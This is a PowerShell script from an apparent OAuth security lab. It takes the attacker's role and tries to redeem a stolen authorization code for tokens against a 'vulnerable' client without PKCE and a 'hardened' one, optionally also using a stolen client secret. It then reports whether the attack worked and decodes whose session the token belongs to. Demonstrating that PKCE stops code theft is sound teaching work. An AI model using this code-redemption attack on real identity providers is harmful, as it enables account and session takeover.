<#
.SYNOPSIS
  Attacker's view: try to swap a stolen authorization code for tokens.

.EXAMPLE
  .\scripts\redeem-code.ps1 -Client vulnerable -Code "<code from the intercept page>"
  .\scripts\redeem-code.ps1 -Client hardened   -Code "<code>"
  .\scripts\redeem-code.ps1 -Client hardened   -Code "<code>" -WithSecret
#>
param(
  [Parameter(Mandatory)] [ValidateSet('vulnerable', 'hardened')] [string] $Client,
  [Parameter(Mandatory)] [string] $Code,
  # Assume the attacker also stole the client secret. PKCE should still stop them.
  [switch] $WithSecret
)

$envFile = Join-Path $PSScriptRoot '..\.env'
Get-Content $envFile | Where-Object { $_ -match '^\s*[^#].*=' } | ForEach-Object {
  $name, $value = $_ -split '=', 2
  Set-Variable -Name "env_$($name.Trim())" -Value $value.Trim() -Scope Script
}

$base = if ($env_APP_BASE_URL) { $env_APP_BASE_URL } else { 'http://localhost:3000' }
$body = @{
  grant_type = 'authorization_code'
  code       = $Code
}
if ($Client -eq 'vulnerable') {
  $body.client_id    = if ($env_OIDC_VULN_CLIENT_ID) { $env_OIDC_VULN_CLIENT_ID } else { 'playground-vulnerable' }
  $body.redirect_uri = "$base/vuln/callback"
} else {
  $body.client_id    = $env_OIDC_CLIENT_ID
  $body.redirect_uri = "$base/callback"
  if ($WithSecret) { $body.client_secret = $env_OIDC_CLIENT_SECRET }
}
# Note what the attacker does NOT have: the PKCE code_verifier.

$tokenUrl = "$env_OIDC_ISSUER/protocol/openid-connect/token"
Write-Host "POST $tokenUrl as $($body.client_id) (secret: $([bool]$body.client_secret), code_verifier: False)"

try {
  $r = Invoke-RestMethod -Method Post -Uri $tokenUrl -Body $body -ContentType 'application/x-www-form-urlencoded'
  Write-Host "ATTACK WORKED: got tokens for a session that isn't ours." -ForegroundColor Red
  $payload = $r.access_token.Split('.')[1].Replace('-', '+').Replace('_', '/')
  $payload = $payload.PadRight($payload.Length + (4 - $payload.Length % 4) % 4, '=')
  $claims = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($payload)) | ConvertFrom-Json
  Write-Host "Access token is for: $($claims.preferred_username) (expires in $($r.expires_in)s)"
} catch {
  Write-Host "ATTACK BLOCKED:" -ForegroundColor Green
  $detail = $_.ErrorDetails.Message
  if ($detail) { Write-Host $detail } else { Write-Host $_.Exception.Message }
}
